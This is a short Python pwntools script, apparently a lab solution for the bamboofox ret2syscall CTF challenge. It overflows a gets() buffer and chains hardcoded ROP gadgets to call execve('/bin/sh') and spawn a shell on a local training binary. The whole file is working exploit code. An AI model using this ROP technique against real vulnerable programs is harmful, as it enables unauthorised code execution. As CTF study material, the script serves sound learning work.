#!/usr/bin/env python3
# 实验2A - ret2syscall
# 漏洞: gets(buf) 溢出；程序静态链接，无 system 可用，栈不可执行
# 思路: 纯 ROP 布置 execve("/bin/sh", NULL, NULL) -> eax=11, ebx=binsh, ecx=0, edx=0
from pwn import *

context(arch='i386', os='linux', log_level='info')

CHALL = '/home/momoi/lab2a/challenges/pwn/linux/user-mode/stackoverflow/ret2syscall/bamboofox-ret2syscall'
POP_EAX          = 0x080bb196   # pop eax ; ret
POP_EDX_ECX_EBX  = 0x0806eb90   # pop edx ; pop ecx ; pop ebx ; ret
INT_0X80         = 0x08049421   # int 0x80
BIN_SH           = 0x080be408   # .rodata 中的 "/bin/sh"

payload  = b'A' * 112
payload += p32(POP_EAX) + p32(11)                  # eax = SYS_execve
payload += p32(POP_EDX_ECX_EBX) + p32(0) + p32(0) + p32(BIN_SH)  # edx=0, ecx=0, ebx="/bin/sh"
payload += p32(INT_0X80)

p = process('./rop', cwd=CHALL)
p.recvuntil(b'What do you plan to do?\n')
p.sendline(payload)
sleep(0.5)
p.sendline(b'echo "[+] PWNED by ret2syscall"; id; exit')
print(p.recvall(timeout=3).decode('latin-1', errors='replace'))
